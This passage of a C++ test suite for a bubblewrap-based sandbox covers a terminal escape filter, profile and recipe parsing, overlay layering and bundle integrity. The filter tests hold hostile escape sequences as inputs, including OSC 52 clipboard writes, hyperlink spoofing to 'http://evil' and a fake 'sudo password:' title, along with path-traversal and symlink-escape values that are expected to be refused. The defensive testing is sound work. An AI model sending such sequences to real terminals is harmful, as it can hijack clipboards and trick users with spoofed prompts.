        CHECK(t.feed("\033]52;c;" + std::string(TermFilter::kMaxClipOsc + 8, 'A') + "\007").empty() && t.take_clipboard().empty());
    });

    test("terminal filter: hostile sequences are dropped", [] {
        auto f = [](const std::string& in) { TermFilter t; return t.feed(in); };
        CHECK(f("a\033]52;c;Zm9v\007b") == "ab");                          // OSC 52 clipboard write (BEL)
        CHECK(f("a\033]52;c;Zm9v\033\\b") == "ab");                        // ... (ST)
        CHECK(f("\033]8;;http://evil\033\\click\033]8;;\033\\") == "click");   // hyperlink spoofing
        CHECK(f("\033]2;sudo password:\007") == "\033]2;[sandbox] sudo password:\033\\");
        CHECK(f("\033]0;a\nb\033\\") == "\033]2;[sandbox] ab\033\\");      // control chars stripped from titles
        CHECK(f("\033]4;1;rgb:00/00/00\007\033]10;rgb:00/00/00\007") == "");   // setting colours could hide text
        CHECK(f("\033[21t\033[8;100;300t\033[22;0t") == "");               // title report (answerback injection), resize, push title
        CHECK(f("a\033P$q\"p\033\\b") == "ab");                            // DCS
        CHECK(f("a\033_Gf=100;AAAA\033\\b") == "ab");                      // APC (kitty graphics)
        CHECK(f("\033Ptmux;\033\033]52;;x\007\033\\") == "");              // tmux passthrough smuggling an OSC 52
        CHECK(f("\033c\033Z\033[?3h\033[2h\033[5i\033%@\033 G") == "");    // RIS, DECID, DECCOLM, keyboard lock, media copy, UTF-8 off, S8C1T
        CHECK(f("a\005b") == "ab");                                        // ENQ (answerback)
        CHECK(f("a\302\233[31mb") == "a[31mb");                            // C1 CSI (U+009B) neutralised, text stays visible
        CHECK(f("a\233b") == "ab");                                        // raw 8-bit CSI
        CHECK(f("\033[1;2;3;4;5;6;7;8;9;10;11;12;13;14;15;16;17;18;19;20;21;22;23;24;25;26;27;28;29;30;31;32;33;34;35;36;37;38;39;40;41;42;43;44;45;46;47;48;49;50;51;52;53;54;55;56;57;58;59;60;61;62;63;64;65m") == "");   // over-long CSI
        std::string flood = "\033P" + std::string(70000, 'x') + "tail";   // an unterminated string must not swallow output forever
        std::string out = f(flood);
        CHECK(out.size() >= 4 && out.compare(out.size() - 4, 4, "tail") == 0);
    });

    test("terminal filter: restore() undoes modes a dead sandbox left on", [] {
        TermFilter t;
        t.feed("\033[?1049h\033[?1000h\033[?1006h\033[?25l\033[?2004h\033[?1h");
        std::string r = t.restore();
        for (const char* want : {"\033[?1000l", "\033[?1006l", "\033[?2004l", "\033[?1l", "\033[?25h", "\033[?1049l", "\033[0m"})
            CHECK(r.find(want) != std::string::npos);
        TermFilter clean;
        clean.feed("\033[?1049h\033[?1049l\033[?25l\033[?25h");
        CHECK(clean.restore().find("1049") == std::string::npos && clean.restore().find("25") == std::string::npos);
    });

    // ---- data files: data/lib, data/os ------------------------------------------------------------------
    // A throwaway data root with two libs, a host OS (with a lock for THIS architecture) and a bundle OS.
    struct DataRoot {
        std::string d;
        DataRoot() {
            char tmpl[] = "/tmp/hf-data-XXXXXX";
            d = mkdtemp(tmpl);
            fs::create_directories(d + "/lib"); fs::create_directories(d + "/os");
            write_file(d + "/lib/base.profile", "[lib]\nsonames = libc.so.*\n", 0644);
            write_file(d + "/lib/shell.profile", "[lib]\ncommands = sh bash\n", 0644);
            write_file(d + "/os/fakeos-1.profile",
                       "[os]\nkind = host\nid = fakeos\nversion = 1\n"
                       "[files." + host_arch() + ".base]\nbind = /usr/lib/libc.so.6\nbind = /usr/lib/ld.so\n"
                       "[files." + host_arch() + ".shell]\nbind = /usr/lib/libc.so.6\nbind = /usr/lib/libtinfo.so.6\n", 0644);
            write_file(d + "/os/alpine-x.profile",
                       "[os]\nkind = bundle\nalpine_version = 3.24.3\nalpine_sha256 = " + std::string(64, 'a') + "\npackages = git curl\n", 0644);
            write_file(d + "/os/alpine-y.profile", "[os]\nkind = bundle\nalpine_version = 3.23.0\npackages = git curl\n", 0644);
            fs::create_directories(d + "/recipe");
            write_file(d + "/recipe/hello.profile", "[recipe]\ndescription = says hello\nos = alpine-x\nshared = no\nneeds = sh\n[build]\nrun = echo hello > \"$HOME/hello\"\n", 0644);
            write_file(d + "/recipe/wrongos.profile", "[recipe]\nos = alpine-y\nshared = no\n[build]\nrun = true\n", 0644);
        }
        ~DataRoot() { std::error_code ec; fs::remove_all(d, ec); }
    };

    test("data files: parsing is strict", [] {
        CHECK(parse_lib("[lib]\ncommands = a b\nneeds = base\npaths = /usr/lib/x*\n", "t", "x").commands.size() == 2);
        THROWS(ProfileError, parse_lib("[lib]\nbogus = 1\n", "t", "x"));
        THROWS(ProfileError, parse_lib("[lib]\npaths = relative\n", "t", "x"));
        THROWS(ProfileError, parse_lib("[lib]\ncommands = ../evil\n", "t", "x"));
        THROWS(ProfileError, parse_lib("[lib]\nname = other\n", "t", "x"));            // must match the file name
        THROWS(ProfileError, parse_os("[os]\nid = a\n", "t", "x"));                      // kind is required
        THROWS(ProfileError, parse_os("[os]\nkind = bundle\nid = a\n", "t", "x"));       // host-only key in a bundle
        THROWS(ProfileError, parse_os("[os]\nkind = host\nid = a\nalpine_version = 3\n", "t", "x"));
        THROWS(ProfileError, parse_os("[os]\nkind = host\nid = a\n[files.x86_64.b]\nbind = rel\n", "t", "x"));
        THROWS(ProfileError, parse_os("[os]\nkind = bundle\nalpine_sha256 = zz\n", "t", "x"));
        // unified recipes: one parser, shared = yes|no is the scope flag
        Recipe dr = parse_recipe("[recipe]\nos = alp\ndescription = d\nshared = no\nneeds = go git\n[build]\nrun = a\nrun = b $HOME\n", "t", "x");
        CHECK((dr.needs == Strings{"go", "git"}) && (dr.run == Strings{"a", "b $HOME"}) && !dr.digest.empty());
        CHECK(dr.os == "alp" && dr.net == NetMode::None && !dr.shared && !dr.cache);       // restrictive defaults
        const std::string base = "[recipe]\nos = alp\nshared = no\n";
        CHECK(parse_recipe(base + "[build]\nrun = a\n", "t", "x").digest != parse_recipe(base + "[build]\nrun = b\n", "t", "x").digest);   // edits are detectable
        CHECK(parse_recipe(base + "[build]\nrun = a\n", "t", "x").digest == sha256_str("alp|none|||a"));    // pre-files stamp formula stays stable
        CHECK(parse_recipe("[recipe]\nos = alp\nshared = yes\n[build]\nrun = a\n", "t", "x").digest == sha256_str("artifact-v1|alp|none||a"));
        CHECK(parse_recipe(base + "needs = go\n[build]\nrun = a\n", "t", "x").digest != parse_recipe(base + "[build]\nrun = a\n", "t", "x").digest);
        CHECK(parse_recipe(base + "[network]\nmode = pasta\n[build]\nrun = a\n", "t", "x").net == NetMode::Pasta);
        CHECK(parse_recipe(base + "[network]\nmode = pasta\n[build]\nrun = a\n", "t", "x").digest != parse_recipe(base + "[build]\nrun = a\n", "t", "x").digest);
        CHECK(parse_recipe("[recipe]\nos = other\nshared = no\n[build]\nrun = a\n", "t", "x").digest != parse_recipe(base + "[build]\nrun = a\n", "t", "x").digest);
        // packages mode: apk names installed into a copy of the userland, diff becomes a read-only layer
        Recipe pd = parse_recipe(base + "packages = a b\n[network]\nmode = pasta\n", "t", "x");
        CHECK((pd.packages == Strings{"a", "b"}) && pd.run.empty());
        CHECK(pd.digest != parse_recipe(base + "[network]\nmode = pasta\n[build]\nrun = a\n", "t", "x").digest);   // packages is part of the digest
        CHECK((parse_recipe(base + "packages = a\npackages = b\n[network]\nmode = pasta\n", "t", "x").packages == Strings{"a", "b"}));
        THROWS(ProfileError, parse_recipe(base + "packages = a\n[network]\nmode = pasta\n[build]\nrun = b\n", "t", "x"));  // both: no
        THROWS(ProfileError, parse_recipe(base + "packages = a\n[build]\nrun = b\n", "t", "x"));                            // packages needs pasta
        THROWS(ProfileError, parse_recipe(base + "packages = ../a\n[network]\nmode = pasta\n", "t", "x"));                  // names, not paths
        THROWS(ProfileError, parse_recipe("[recipe]\nshared = no\n[build]\nrun = a\n", "t", "x"));                  // os is required: musl vs glibc matters
        THROWS(ProfileError, parse_recipe("[recipe]\nos = alp\n[build]\nrun = a\n", "t", "x"));                     // shared is required: no implicit scope
        THROWS(ProfileError, parse_recipe(base + "description = nothing to run\n", "t", "x"));
        THROWS(ProfileError, parse_recipe(base + "[build]\nbogus = a\n", "t", "x"));
        THROWS(ProfileError, parse_recipe(base + "needs = ../x\n[build]\nrun = a\n", "t", "x"));
        THROWS(ProfileError, parse_recipe(base + "[build]\nrun = a\n[other]\nk = v\n", "t", "x"));
        THROWS(ProfileError, parse_recipe(base + "name = other\n[build]\nrun = a\n", "t", "x"));
        THROWS(ProfileError, parse_recipe(base + "[network]\nmode = host\n[build]\nrun = a\n", "t", "x"));   // host shares abstract sockets
        THROWS(ProfileError, parse_recipe(base + "[network]\nmode = wireguard\n[build]\nrun = a\n", "t", "x"));
        THROWS(ProfileError, parse_recipe("[recipe]\nos = ../x\nshared = no\n[build]\nrun = a\n", "t", "x"));
        THROWS(ProfileError, parse_recipe(base + "cache = yes\n[build]\nrun = a\n", "t", "x"));      // cache belongs to shared outputs
        THROWS(ProfileError, parse_recipe(base + "tool = .local/bin\npackages = x\n[network]\nmode = pasta\n", "t", "x"));
        // shared = yes: a read-only output built once in a clean bundle sandbox
        Recipe ar = parse_recipe("[recipe]\ndescription = d\nos = alp\nshared = yes\ncache = yes\nneeds = python3\n[network]\nmode = pasta\n[build]\nrun = a\nrun = b $ARTIFACT_DIR\n", "t", "x");
        CHECK(ar.os == "alp" && ar.net == NetMode::Pasta && ar.shared && ar.cache && (ar.needs == Strings{"python3"}) && ar.run.size() == 2 && !ar.digest.empty());
        CHECK(parse_recipe("[recipe]\nos = alp\nshared = yes\n[build]\nrun = a\n", "t", "x").digest != parse_recipe("[recipe]\nos = alp\nshared = yes\n[build]\nrun = b\n", "t", "x").digest);
        CHECK(parse_recipe("[recipe]\nos = alp\nshared = yes\n[build]\nrun = a\n", "t", "x").digest != parse_recipe("[recipe]\nos = alp\nshared = yes\n[network]\nmode = pasta\n[build]\nrun = a\n", "t", "x").digest);
        CHECK(parse_recipe("[recipe]\nos = alp\nshared = yes\n[build]\nrun = a\n", "t", "x").digest != parse_recipe("[recipe]\nos = other\nshared = yes\n[build]\nrun = a\n", "t", "x").digest);
        THROWS(ProfileError, parse_recipe("[recipe]\nos = alp\nshared = yes\n", "t", "x"));              // needs a build step
        THROWS(ProfileError, parse_recipe("[recipe]\nshared = yes\n[build]\nrun = a\n", "t", "x"));      // needs an os
        THROWS(ProfileError, parse_recipe("[recipe]\nos = ../alp\nshared = yes\n[build]\nrun = a\n", "t", "x"));
        THROWS(ProfileError, parse_recipe("[recipe]\nos = alp\nshared = yes\ntool = x\n[build]\nrun = a\n", "t", "x"));  // tool is home-only
        THROWS(ProfileError, parse_recipe("[recipe]\nos = alp\nshared = yes\npackages = x\n[network]\nmode = pasta\n", "t", "x"));
        THROWS(ProfileError, parse_recipe("[recipe]\nos = alp\nshared = yes\n[network]\nmode = host\n[build]\nrun = a\n", "t", "x"));
        THROWS(ProfileError, parse_recipe("[recipe]\nos = alp\nshared = yes\n[build]\nrun = a\n[other]\nk = v\n", "t", "x"));
        THROWS(ProfileError, parse_recipe("[recipe]\nos = alp\nshared = yes\n[build]\nrun = \n", "t", "x"));
        THROWS(ProfileError, parse_recipe("[recipe]\nos = alp\nshared = yes\n[build]\nrun = a\nname = other\n", "t", "x"));
        // shared recipe build assets: plain names in data/recipe/NAME/, regular files only
        Recipe fr = parse_recipe("[recipe]\nos = alp\nshared = yes\n[build]\nfiles = a.c b.h\nrun = true\n", "t", "x");
        CHECK((fr.files == Strings{"a.c", "b.h"}) && fr.assets.empty());
        THROWS(ProfileError, parse_recipe(base + "[build]\nfiles = a.c\nrun = a\n", "t", "x"));                              // local recipes have no clean build $HOME
        THROWS(ProfileError, parse_recipe("[recipe]\nos = alp\nshared = yes\n[build]\nfiles = ../a.c\nrun = a\n", "t", "x"));
        THROWS(ProfileError, parse_recipe("[recipe]\nos = alp\nshared = yes\n[build]\nfiles = dir/a.c\nrun = a\n", "t", "x"));
        THROWS(ProfileError, parse_recipe("[recipe]\nos = alp\nshared = yes\n[build]\nfiles = a.c a.c\nrun = a\n", "t", "x"));
        THROWS(ProfileError, parse_recipe("[recipe]\nos = alp\nshared = yes\n[build]\nfiles = .hidden\nrun = a\n", "t", "x"));
        THROWS(ProfileError, parse_recipe("[dep]\nos = alp\n[install]\nrun = a\n", "t", "x"));          // replaced by [recipe]
        THROWS(ProfileError, parse_recipe("[artifact]\nos = alp\n[build]\nrun = a\n", "t", "x"));
        CHECK(is_exact_alpine_release("3.24.3") && is_exact_alpine_release("v3.24.3"));
        CHECK(!is_exact_alpine_release("latest-stable") && !is_exact_alpine_release("v3.24") && !is_exact_alpine_release("edge") && !is_exact_alpine_release(""));
        std::string branch;
        CHECK(is_exact_alpine_release("3.24.3", &branch) && branch == "v3.24");
        THROWS(ProfileError, parse_os("[os]\nkind = bundle\nalpine_version = latest-stable\n", "t", "x"));          // moving alias: cannot be pinned
        THROWS(ProfileError, parse_os("[os]\nkind = bundle\n", "t", "x"));                                         // version is required
        THROWS(ProfileError, parse_os("[os]\nkind = bundle\nalpine_version = 3.24.3\nalpine_mirror = http://x\n", "t", "x"));   // https only
        CHECK(parse_os("[os]\nkind = bundle\nalpine_version = 3.24.3\n", "t", "x").alpine_version == "3.24.3");
        THROWS(ProfileError, parse_profile("[profile]\nos = ../x\n", "t"));                // names become file names
        CHECK((parse_profile("[libs]\nuse = python3 git\nuse = nvim\n", "t").lib_use == Strings{"python3", "git", "nvim"}));
        OsDef o = parse_os("[os]\nkind = host\nid = Debian\nversion = 12\n[files.x86_64.py.thon]\nbind = /a\nbind = /b\n", "t", "debian-12");
        CHECK(o.id == "debian" && o.files["x86_64"]["py.thon"] == (Strings{"/a", "/b"}));
        OsDef rt = parse_os(render_os(o), "t", "debian-12");                              // render_os round-trips
        CHECK(rt.files == o.files && rt.id == o.id && rt.version == o.version);
        CHECK(valid_data_name("python3") && !valid_data_name("../x") && !valid_data_name("A") && !valid_data_name(""));
    });

    test("data files: recipe [build] files are loaded, hashed and confined", [] {
        char tmpl[] = "/tmp/hf-recipe-XXXXXX";
        const std::string d = mkdtemp(tmpl);
        fs::create_directories(d + "/recipe/demo");
        const std::string text = "[recipe]\nos = alpine-x\nshared = yes\n[build]\nfiles = a.c\nrun = cc a.c\n";
        write_file(d + "/recipe/demo.profile", text, 0644);
        write_file(d + "/recipe/demo/a.c", "int x;\n", 0644);
        Recipe r1 = load_recipe("demo", {d});
        CHECK((r1.files == Strings{"a.c"}) && r1.assets.size() == 1 && r1.assets[0].second == "int x;\n");
        write_file(d + "/recipe/demo/a.c", "int y;\n", 0644);
        Recipe r2 = load_recipe("demo", {d});
        CHECK(r1.digest != r2.digest);                                                     // asset bytes are part of the stamp
        CHECK(parse_recipe(text, "t", "demo").digest != r2.digest);                       // parse_recipe alone does not load contents
        // missing files, a missing asset directory and symlinked assets fail closed
        write_file(d + "/recipe/missing.profile", "[recipe]\nos = alpine-x\nshared = yes\n[build]\nfiles = nope.c\nrun = true\n", 0644);
        THROWS(ProfileError, load_recipe("missing", {d}));
        write_file(d + "/recipe/nodir.profile", "[recipe]\nos = alpine-x\nshared = yes\n[build]\nfiles = a.c\nrun = true\n", 0644);
        THROWS(ProfileError, load_recipe("nodir", {d}));
        write_file(d + "/outside.c", "secret\n", 0600);
        fs::create_symlink(d + "/outside.c", d + "/recipe/demo/link.c");
        write_file(d + "/recipe/link.profile", "[recipe]\nos = alpine-x\nshared = yes\n[build]\nfiles = link.c\nrun = true\n", 0644);
        THROWS(ProfileError, load_recipe("link", {d}));
        std::error_code ec; fs::remove_all(d, ec);
    });

    test("plan: package deps are stacked over the userland with a read-only overlay", [] {
        char tmpl[] = "/tmp/hf-plan2-XXXXXX";
        std::string d = mkdtemp(tmpl);
        User u = fake_user(); u.home = d + "/home"; fs::create_directories(u.home);
        u.runtime_dir = d + "/run";
        Policy pol(u, {});
        Profile p = parse_profile("[profile]\nname=b\nmode=bundle\ncommand=sh\nos=alpine-x\n[recipes]\nuse = pkg\n", "t");
        Recipe dr = parse_recipe("[recipe]\nos = alpine-x\nshared = no\npackages = x\n[network]\nmode = pasta\n", "o", "pkg");
        p.recipes = {dr};                                                     // build_plan reads recipes directly
        PlanCtx c; c.user = u; c.paths = make_paths(u, "b", "alpine-x");
        c.paths.data = d + "/data"; c.paths.home = d + "/data/home"; c.paths.state = d + "/data/profiles/b";
        c.paths.rootfs = d + "/rootfs"; c.paths.bundle = d + "/rootfs";
        c.policy = &pol; c.session = d + "/sess"; fs::create_directories(c.session);
        const fs::path R = c.paths.rootfs;
        fs::create_directories(R / "usr/bin"); fs::create_directories(R / "etc/ssl");
        fs::create_symlink("usr/bin", R / "bin");
        write_file(R / "etc/gone.conf", "x", 0644);
        const fs::path dep_dir = c.paths.state / "deps" / "pkg", L = dep_dir / "root";

        // not installed yet: the userland alone, no overlay
        Strings a = build_plan(p, c).b.args();
        CHECK(has_seq(a, {"--ro-bind", (R / "usr").string(), "/usr"}));
        CHECK(!has_seq(a, {"--ro-overlay", "/usr"}));

        fs::create_directories(L / "usr/include");                            // a NEW name under /usr
        fs::create_directories(L / "etc/ssl");
        fs::create_directories(L / "var/cache");
        fs::create_directories(L / "var/tmp");
        fs::create_directories(L / "opt/app");
        write_file(L / "etc/resolv.conf", "nameserver 10.0.0.1\n", 0644);
        fs::create_symlink("/etc/passwd", L / "etc/link");
        CHECK(::mknod((L / "etc/gone.conf").c_str(), S_IFCHR, 0) == 0);
        a = build_plan(p, c).b.args();
        CHECK(has_seq(a, {"--overlay-src", (R / "usr").string(), "--overlay-src", (L / "usr").string(), "--ro-overlay", "/usr"}));
        CHECK(!has_seq(a, {"--dir", "/usr/include"}));                         // nothing is created inside a ro mount
        CHECK(has_seq(a, {"--symlink", "usr/bin", "/bin"}));
        CHECK(has_seq(a, {"--overlay-src", (R / "etc/ssl").string(), "--overlay-src", (L / "etc/ssl").string(), "--ro-overlay", "/etc/ssl"}));
        CHECK(has_seq(a, {"--ro-bind", (L / "var/cache").string(), "/var/cache"}));
        CHECK(!has_seq(a, {"--ro-bind", (L / "var/tmp").string(), "/var/tmp"}));
        CHECK(has_seq(a, {"--ro-bind", (L / "opt").string(), "/opt"}));
        CHECK(has_seq(a, {"--symlink", "/etc/passwd", "/etc/link"}));          // never a bind source (host resolution)
        CHECK(std::find(a.begin(), a.end(), "/etc/gone.conf") == a.end());     // whiteout: removed
        CHECK(std::find(a.begin(), a.end(), (L / "etc/resolv.conf").string()) == a.end());   // synthetic /etc wins

        // a layer in the pre-overlay format is refused, not half-mounted
        write_file(dep_dir / "manifest", "F usr/bin/tool\n", 0600);
        THROWS(Error, build_plan(p, c));
        fs::remove_all(d);
    });

    test("recipe layer: packages layer (diff over the userland)", [] {
        char tmpl[] = "/tmp/hf-delta-XXXXXX";
        std::string d = mkdtemp(tmpl);
        const fs::path base = d + "/base", inst = d + "/inst", delta = d + "/delta";
        for (const fs::path& t : {base, inst}) {
            fs::create_directories(t / "usr/bin");
            fs::create_directories(t / "usr/share/old");
            fs::create_directories(t / "etc");
            write_file(t / "etc/same", "c", 0644);
            fs::create_symlink("busybox", t / "usr/bin/same");
        }
        write_file(base / "usr/bin/tool", "v1", 0755);
        write_file(inst / "usr/bin/tool", "v2", 0755);                         // changed
        write_file(base / "etc/f", "c", 0644);                                 // removed
        write_file(base / "usr/share/old/x", "x", 0644);
        fs::remove_all(inst / "usr/share/old");                                // removed directory
        fs::create_directories(inst / "usr/include");                          // new, empty
        fs::create_symlink("tool", base / "usr/bin/ret");
        fs::create_symlink("/bin/busybox", inst / "usr/bin/ret");              // retargeted
        fs::create_directories(inst / "lib/apk/db");                           // bookkeeping
        fs::create_directories(inst / "var/lib/dpkg");
        write_file(inst / "var/lib/dpkg/status", "db", 0644);
        write_file(inst / "lib/apk/db/installed", "db", 0644);
        fs::create_directories(inst / "home/u");                               // the install sandbox's own mount point
        std::string big(20u << 20, 'a');                                      // a binary past read_file's limit
        write_file(base / "usr/bin/big-same", big, 0755);
        write_file(inst / "usr/bin/big-same", big, 0755);
        write_file(base / "usr/bin/big-changed", big, 0755);
        big.back() = 'b';
        write_file(inst / "usr/bin/big-changed", big, 0755);
        write_delta(base, inst, delta);
        CHECK(read_file(delta / "usr/bin/tool") == "v2");
        CHECK(fs::is_directory(delta / "usr/include"));
        CHECK(fs::read_symlink(delta / "usr/bin/ret") == "/bin/busybox");
        CHECK(fs::is_character_file(delta / "etc/f"));
        CHECK(fs::is_character_file(delta / "usr/share/old"));
        CHECK(!fs::exists(delta / "etc/same"));
        CHECK(fs::symlink_status(delta / "usr/bin/same").type() == fs::file_type::not_found);
        CHECK(!fs::exists(delta / "lib/apk"));
        CHECK(!fs::exists(delta / "var/lib/dpkg"));
        CHECK(!fs::exists(delta / "home"));
        CHECK(!fs::exists(delta / "usr/bin/big-same"));
        CHECK(fs::file_size(delta / "usr/bin/big-changed") == big.size());
        // special files are never layered (a 0:0 device would forge a whiteout)
        CHECK(::mknod((inst / "usr/bin/dev").c_str(), S_IFCHR, 0) == 0);
        THROWS(Error, write_delta(base, inst, delta));
        fs::remove(inst / "usr/bin/dev");
        // changes outside the mounted roots would be silently lost: refused
        fs::create_directories(inst / "mystery");
        THROWS(Error, write_delta(base, inst, delta));
        fs::remove_all(d);
    });

    test("bwrap: the minimum version is 0.12.0", [] {
        THROWS(Error, require_bwrap(BwrapVersion{0, 11, 2}));                  // follows symlinks out of the sandbox
        THROWS(Error, require_bwrap(BwrapVersion{}));                          // unparsable: fail closed
        require_bwrap(BwrapVersion{0, 12, 0});
        require_bwrap(BwrapVersion{0, 13, 1});
    });

    test("data files: host detection and OS matching", [] {
        DataRoot r;
        write_file(r.d + "/os-release", "NAME=\"Fake OS\"\nID=fakeos\nVERSION_ID=\"1.2\"\n", 0644);
        HostId h = read_host_id(r.d + "/os-release");
        CHECK(h.id == "fakeos" && h.version == "1.2" && suggest_os_name(h) == "fakeos-1.2");
        auto m = match_host_os({r.d}, h);                                                  // os version "1" matches host "1.2"
        CHECK(m.has_value() && m->name == "fakeos-1");
        CHECK(!match_host_os({r.d}, HostId{"otheros", "1"}).has_value());
    });
    test("host os release: the id is read when /etc/os-release is a symlink", [] {
        // read_file() uses O_NOFOLLOW; many distros ship /etc/os-release as a symlink to /usr/lib/os-release.
        if (fs::exists("/etc/os-release")) CHECK(!read_host_id().id.empty());
    });

    test("data files: bundle profiles take the OS file, sharing and integrity", [] {
        DataRoot r;
        const std::string a = "[profile]\nname=one\nmode=bundle\ncommand=sh\nos=alpine-x\n";
        Profile p = parse_profile(a, "t"), q = parse_profile("[profile]\nname=two\nmode=bundle\ncommand=sh\nos=alpine-x\n[recipes]\nuse = hello hello\n", "t");
        Profile y = parse_profile("[profile]\nname=three\nmode=bundle\ncommand=sh\nos=alpine-y\n", "t");
        for (Profile* x : {&p, &q, &y}) resolve_profile_data(*x, {r.d});
        CHECK(p.alpine_version == "3.24.3" && p.alpine_sha256 == std::string(64, 'a') && p.os_packages == (Strings{"git", "curl"}) && p.bundle_id == "alpine-x");
        User u = fake_user();
        Paths pa = make_paths(u, p.name, p.bundle_id), pb = make_paths(u, q.name, q.bundle_id);
        CHECK(pa.rootfs == pb.rootfs && pa.home != pb.home);                               // userland shared, $HOME never
        CHECK(bundle_spec(p) == bundle_spec(q) && bundle_spec(p) != bundle_spec(y));       // local recipes are per profile; version/packages are the OS's
        CHECK(p.recipes.empty() && q.recipes.size() == 1 && q.recipes[0].name == "hello"); // duplicates in `use` install once
        CHECK(q.recipes[0].needs == Strings{"sh"} && q.recipes[0].run.size() == 1 && !q.recipes[0].digest.empty());
        CHECK(local_recipe_stamp(q, q.recipes[0]) == local_recipe_stamp(q, q.recipes[0]));
        Profile other_home = q;
        other_home.fake_user = "someone-else";
        CHECK(local_recipe_stamp(q, q.recipes[0]) != local_recipe_stamp(other_home, q.recipes[0]));                // installed into $HOME: the path is part of the stamp
        {   // a `packages` recipe is a diff over the userland, so its stamp also covers the os spec it was diffed against
            Recipe pd = parse_recipe("[recipe]\nos = alpine-x\nshared = no\npackages = x\n[network]\nmode = pasta\n", "t", "pkg");
            Profile other_os = p; other_os.os_packages = {"git", "curl", "extra"};
            CHECK(local_recipe_stamp(p, pd) != local_recipe_stamp(other_os, pd));                            // different os packages => re-diff
            Recipe pd2 = q.recipes[0]; pd2.packages = {"x"}; pd2.run.clear(); pd2.net = NetMode::Pasta;
            pd2.digest = sha256_str("pkg|pasta|x||");                                      // digest is internal: keep consistent
            CHECK(local_recipe_stamp(q, pd2) == local_recipe_stamp(q, pd2));
        }
        Profile host = parse_profile("[profile]\nname=h\ncommand=sh\n[recipes]\nuse = hello\n", "t");   // mode = host
        THROWS(ProfileError, resolve_profile_data(host, {r.d}));                           // nothing writable to install into
        CHECK(q.recipes[0].os == "alpine-x" && q.recipes[0].net == NetMode::None);              // taken from the recipe, not assumed
        {   // a local recipe is the using profile with ONLY the documented overrides: identity, seccomp, terminal, os, home stay the profile's
            Profile busy = q;
            busy.net = NetMode::Wireguard; busy.cwd = CwdMode::Yes; busy.display = parse_display("[display]\nserver = xephyr\nwm = i3\n", "o", "d"); busy.display_use = "d"; busy.allow_host_display = true; busy.audio = AudioMode::Pulse;
            busy.clipboard_out = true; busy.seccomp = "none"; busy.terminal = TermMode::Passthrough; busy.recipe_use = {"hello"};
            busy.camera = CameraMode::V4l2; busy.gpu = GpuMode::Amdgpu; busy.gpu_allow_host_network = true;
            busy.limits.memory_bytes = 1ull << 30; busy.limits.cpus = 1; busy.limits.pids = 64;
            busy.screencast = ScreencastMode::Portal;
            Recipe pasta = q.recipes[0];
            pasta.net = NetMode::Pasta;
            Profile dp = local_recipe_profile(busy, pasta);
            CHECK(dp.net == NetMode::Pasta && dp.cwd == CwdMode::None && !dp.display && dp.display_use.empty() && !dp.allow_host_display);
            CHECK(dp.audio == AudioMode::None && !dp.clipboard_out && dp.recipe_use.empty() && dp.recipes.empty());
            CHECK(dp.camera == CameraMode::None && dp.gpu == GpuMode::None && dp.screencast == ScreencastMode::None);       // an install sees neither
            CHECK(!dp.gpu_allow_host_network && dp.limits.empty());                             // an install is not limited by the workload's GPU caps
            CHECK(dp.seccomp == "none" && dp.terminal == TermMode::Passthrough);              // inherited from the profile, not forced
            CHECK(dp.name == busy.name && dp.fake_user == busy.fake_user && dp.os == busy.os && dp.bundle_id == busy.bundle_id && dp.root == RootMode::Bundle);
        }
        Profile wrong = parse_profile("[profile]\nname=w\nmode=bundle\ncommand=sh\nos=alpine-x\n[recipes]\nuse = wrongos\n", "t");
        THROWS(ProfileError, resolve_profile_data(wrong, {r.d}));                          // built for another userland: would not run here
        Profile nodep = parse_profile("[profile]\nname=n\nmode=bundle\ncommand=sh\nos=alpine-x\n[recipes]\nuse = nosuchdep\n", "t");
        THROWS(ProfileError, resolve_profile_data(nodep, {r.d}));                          // unknown recipe: fail closed
        THROWS(Error, make_paths(u, "x", "../escape"));
        THROWS(Error, bundle_ensure(p, u, pa, false, true));                               // print/check never download: nothing set up yet
        THROWS(ProfileError, parse_profile("[bundle]\nalpine_version = 3.24.3\n", "t"));   // moved to data/os
        THROWS(ProfileError, parse_profile("[bundle]\npackages = git\n", "t"));
        Profile no_os = parse_profile("[profile]\nname=n\nmode=bundle\ncommand=sh\n", "t");
        THROWS(ProfileError, resolve_profile_data(no_os, {r.d}));                          // bundle profiles must name their os
        Profile host_os = parse_profile("[profile]\nname=n\nmode=bundle\ncommand=sh\nos=fakeos-1\n", "t");
        THROWS(ProfileError, resolve_profile_data(host_os, {r.d}));                        // wrong kind
        Profile missing = parse_profile("[profile]\nname=n\nmode=bundle\ncommand=sh\nos=nope\n", "t");
        THROWS(ProfileError, resolve_profile_data(missing, {r.d}));
        // integrity of the installed bundle
        char tmpl[] = "/tmp/hf-bun-XXXXXX";
        std::string d = mkdtemp(tmpl);
        Paths bp = pa; bp.bundle = d;
        write_file(d + "/spec.stamp", bundle_spec(p) + "\n", 0600);
        write_file(d + "/tarball.sha256", std::string(64, 'a') + "\n", 0600);
        bundle_verify(p, bp);                                                              // built from this os: fine
        bundle_verify(q, bp);                                                              // ... also for the other profile sharing it
        THROWS(Error, bundle_verify(y, bp));                                               // a different os definition under the same bundle dir
        write_file(d + "/tarball.sha256", std::string(64, 'c') + "\n", 0600);
        THROWS(Error, bundle_verify(p, bp));                                               // installed tarball differs from the pinned hash
        fs::remove_all(d);
    });

    test("data files: host profiles resolve libs through the OS file list", [] {
        DataRoot r;
        const std::string head = "[profile]\nname=t\ncommand=sh\nos=fakeos-1\n[bin]\nallow = sh\n";
        Profile p = parse_profile(head + "[libs]\nuse = shell\n", "t");
        resolve_profile_data(p, {r.d});
        CHECK((p.lib_binds == Strings{"/usr/lib/ld.so", "/usr/lib/libc.so.6", "/usr/lib/libtinfo.so.6"}));   // base + shell, deduplicated, sorted
        Profile full = parse_profile(head + "[fs]\nlibs = full\n", "t");
        resolve_profile_data(full, {r.d});
        CHECK(full.lib_binds.empty());                                                     // full needs no lock
        Profile uncovered = parse_profile("[profile]\nname=t\ncommand=sh\nos=fakeos-1\n[bin]\nallow = sh ls\n[libs]\nuse = shell\n", "t");
        THROWS(ProfileError, resolve_profile_data(uncovered, {r.d}));                      // `ls` is provided by no used lib
        Profile nouse = parse_profile(head, "t");
        THROWS(ProfileError, resolve_profile_data(nouse, {r.d}));                          // sh is not covered without `use`
        Profile unknown = parse_profile(head + "[libs]\nuse = nosuchlib\n", "t");
        THROWS(ProfileError, resolve_profile_data(unknown, {r.d}));
        write_file(r.d + "/lib/extra.profile", "[lib]\ncommands = ls\n", 0644);               // a lib with no lock section in the OS file
        Profile nolock = parse_profile(head + "[libs]\nuse = shell extra\n", "t");
        THROWS(ProfileError, resolve_profile_data(nolock, {r.d}));
